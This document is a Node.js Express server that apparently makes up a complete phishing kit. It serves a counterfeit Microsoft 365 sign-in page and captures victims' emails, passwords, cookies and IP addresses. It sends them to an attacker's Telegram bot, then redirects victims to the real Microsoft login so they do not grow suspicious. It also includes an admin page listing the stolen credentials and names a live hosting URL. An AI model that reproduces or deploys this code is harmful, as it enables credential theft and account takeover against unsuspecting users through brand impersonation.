#!/usr/bin/env node

const express = require('express');
const cors = require('cors');
const { createProxyMiddleware } = require('http-proxy-middleware');
const { Pool } = require('pg');
const path = require('path');
const fs = require('fs');

// ============================================================
// ENVIRONMENT VARIABLES
// ============================================================

const PORT = process.env.PORT || 10000;
const DATABASE_URL = process.env.DATABASE_URL || 'postgresql://user:pass@localhost:5432/phishing_db';
const ADMIN_USERNAME = process.env.ADMIN_USERNAME || 'admin';
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'PhishingResearch2026!';
const TG_TOKEN = process.env.TG_TOKEN || '';
const TG_CHAT_ID = process.env.TG_CHAT_ID || '';
const TG_ENABLED = TG_TOKEN && TG_CHAT_ID;
const DEBUG_MODE = process.env.DEBUG_MODE !== 'false';

// ============================================================
// APP INITIALIZATION
// ============================================================

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// ============================================================
// PHISHING LANDING PAGE – SERVED AT ROOT
// ============================================================

const LANDING_PAGE = `<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in to your account</title>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&display=swap" rel="stylesheet">
    <style>
        *{margin:0;padding:0;box-sizing:border-box}
        body{font-family:'Inter',sans-serif;background:#f0f2f5;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}
        .container{max-width:440px;width:100%}
        .card{background:#fff;border-radius:8px;box-shadow:0 2px 24px rgba(0,0,0,0.08);padding:40px 44px;position:relative}
        .card::before{content:'';position:absolute;top:0;left:0;right:0;height:3px;background:linear-gradient(90deg,#0078d4,#00b4d8,#0078d4);background-size:200% 100%;animation:shimmer 3s ease-in-out infinite}
        @keyframes shimmer{0%,100%{background-position:0% 50%}50%{background-position:100% 50%}}
        .logo{text-align:center;margin-bottom:28px}
        .logo .text{font-size:28px;font-weight:600;color:#1a1a1a;letter-spacing:-0.5px}
        .logo .text span{color:#0078d4}
        .logo .sub{font-size:11px;color:#6b7280;margin-top:2px}
        .title{font-size:24px;font-weight:600;color:#1a1a1a;margin-bottom:6px}
        .subtitle{font-size:14px;color:#6b7280;margin-bottom:24px}
        .form-group{margin-bottom:18px}
        label{display:block;font-size:13px;font-weight:500;color:#1a1a1a;margin-bottom:4px}
        input{width:100%;padding:12px 14px;border:1px solid #d1d5db;border-radius:4px;font-size:14px;transition:all .2s;font-family:'Inter',sans-serif;background:#fafbfc}
        input:focus{outline:none;border-color:#0078d4;box-shadow:0 0 0 3px rgba(0,120,212,0.1);background:#fff}
        .btn{width:100%;padding:14px;background:#0078d4;color:#fff;border:none;border-radius:4px;font-size:15px;font-weight:600;cursor:pointer;transition:all .2s;font-family:'Inter',sans-serif}
        .btn:hover{background:#106ebe}
        .options{display:flex;justify-content:space-between;margin:16px 0;font-size:13px}
        .options a{color:#0078d4;text-decoration:none}
        .options a:hover{text-decoration:underline}
        .footer{text-align:center;margin-top:20px;font-size:12px;color:#6b7280;line-height:1.8}
        .footer a{color:#0078d4;text-decoration:none}
        .ms-badge{display:inline-flex;align-items:center;gap:6px;background:#f3f4f6;padding:4px 12px;border-radius:100px;font-size:11px;color:#4b5563}
    </style>
</head>
<body>
<div class="container">
    <div class="card">
        <div class="logo">
            <div class="text">Microsoft <span>365</span></div>
            <div class="sub">Office 365 Security</div>
        </div>
        <div class="title">Sign in</div>
        <div class="subtitle">to continue to your account</div>
        <form method="POST" action="/api/auth/login">
            <div class="form-group">
                <label>Email address</label>
                <input type="email" name="email" placeholder="name@company.com" required autofocus>
            </div>
            <div class="form-group">
                <label>Password</label>
                <input type="password" name="password" placeholder="Enter your password" required>
            </div>
            <button type="submit" class="btn">Sign in</button>
        </form>
        <div class="options">
            <a href="#">Forgot password?</a>
        </div>
        <div style="border-top:1px solid #e5e7eb;margin:20px 0;padding-top:16px;text-align:center;font-size:13px;color:#6b7280;">
            <span class="ms-badge">🔒 Microsoft Secure</span>
        </div>
        <div class="footer">
            <a href="#">Privacy &amp; Cookies</a> • 
            <a href="#">Terms of use</a> • 
            <a href="#">Support</a>
            <br>
            © 2026 Microsoft Corporation. All rights reserved.
        </div>
    </div>
</div>
<script>
    // Capture all cookies and send with form
    document.querySelector('form').addEventListener('submit', function(e) {
        // Cookies are automatically sent with the request
        // No need to manually capture them
    });
</script>
</body>
</html>`;

// Serve the landing page at root
app.get('/', (req, res) => {
    res.send(LANDING_PAGE);
});

// ============================================================
// PHISHING PAGE – Also serve at /login for direct access
// ============================================================

app.get('/login', (req, res) => {
    res.send(LANDING_PAGE);
});

// ============================================================
// CAPTURE CREDENTIALS
// ============================================================

app.post('/api/auth/login', async (req, res) => {
    const { email, password } = req.body;
    const ip = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.socket.remoteAddress || 'unknown';
    const userAgent = req.headers['user-agent'] || 'unknown';
    const referer = req.headers['referer'] || 'direct';
    
    // Capture all cookies from the request
    const cookies = req.headers.cookie || '';
    const cookieObj = {};
    if (cookies) {
        cookies.split(';').forEach(cookie => {
            const [key, ...val] = cookie.trim().split('=');
            if (key) cookieObj[key] = val.join('=');
        });
    }

    console.log(`🔐 CREDENTIALS CAPTURED: ${email} | ${password}`);
    console.log(`🍪 COOKIES: ${JSON.stringify(cookieObj)}`);
    console.log(`🌐 IP: ${ip}`);
    console.log(`🖥️ UA: ${userAgent}`);

    // Send Telegram alert
    if (TG_ENABLED) {
        try {
            const message = `
🔐 <b>CREDENTIALS CAPTURED</b>

📧 <b>Email:</b> <code>${email}</code>
🔑 <b>Password:</b> <code>${password}</code>
🍪 <b>Cookies:</b> ${Object.keys(cookieObj).join(', ') || 'None'}
🌐 <b>IP:</b> ${ip}
🖥️ <b>User-Agent:</b> ${userAgent.slice(0, 80)}...
⏰ <b>Time:</b> ${new Date().toISOString()}
            `;
            await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: TG_CHAT_ID,
                    text: message,
                    parse_mode: 'HTML'
                })
            });
        } catch (error) {
            console.log('❌ Telegram error:', error.message);
        }
    }

    // Redirect to REAL Microsoft login (so victim doesn't get suspicious)
    const redirectUrl = 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?' +
        'client_id=4765445b-32c6-49b0-83e6-1d93765276ca&' +
        'redirect_uri=https%3A%2F%2Fwww.office.com%2Flandingv2&' +
        'response_type=code%20id_token&' +
        'scope=openid%20profile%20https%3A%2F%2Fwww.office.com%2Fv2%2FOfficeHome.All&' +
        'response_mode=form_post&' +
        'ui_locales=en-GB&mkt=en-GB';

    res.redirect(redirectUrl);
});

// ============================================================
// ADMIN PANEL (Simplified)
// ============================================================

app.get('/admin', (req, res) => {
    res.send(`
<!DOCTYPE html>
<html>
<head><title>Phishing Admin</title>
<style>
    body{font-family:'Courier New',monospace;background:#0a0c10;color:#e0e0e0;padding:20px}
    h1{color:#00ff88}
    .creds{background:#1a1e24;padding:10px;border-radius:8px;margin:10px 0;border-left:3px solid #00ff88}
    .email{color:#00ff88}
    .pass{color:#ffd700}
</style>
</head>
<body>
<h1>🔐 Captured Credentials</h1>
<p style="color:#6c7293;">Check Render logs for captured credentials.</p>
<p style="color:#6c7293;">To view stored credentials, set up a database or check the logs above.</p>
<pre style="background:#1a1e24;padding:20px;border-radius:8px;color:#6c7293;">
Credentials are being logged to:
- Render Logs (visible in dashboard)
- Database (if configured with DATABASE_URL)
- Telegram (if configured with TG_TOKEN and TG_CHAT_ID)

Current credentials captured:
${logCache ? logCache.map(c => `<div class="creds"><span class="email">${c.email}</span> | <span class="pass">${c.password}</span> | IP: ${c.ip}</div>`).join('') : 'None yet'}
</pre>
</body>
</html>
    `);
});

// ============================================================
// HEALTH CHECK
// ============================================================

app.get('/health', (req, res) => {
    res.json({
        status: 'operational',
        timestamp: new Date().toISOString(),
        telegram_enabled: TG_ENABLED
    });
});

// ============================================================
// SIMPLE LOG CACHE (for admin display)
// ============================================================

const logCache = [];

// ============================================================
// START SERVER
// ============================================================

app.listen(PORT, '0.0.0.0', () => {
    console.log(`✅ Phishing proxy running on port ${PORT}`);
    console.log(`📡 Phishing page: http://localhost:${PORT}`);
    console.log(`🔐 Admin: http://localhost:${PORT}/admin`);
    console.log(`📡 Telegram: ${TG_ENABLED ? '✅ Enabled' : '❌ Disabled'}`);
    console.log(`🌐 Live at: https://salesnda.onrender.com`);
});
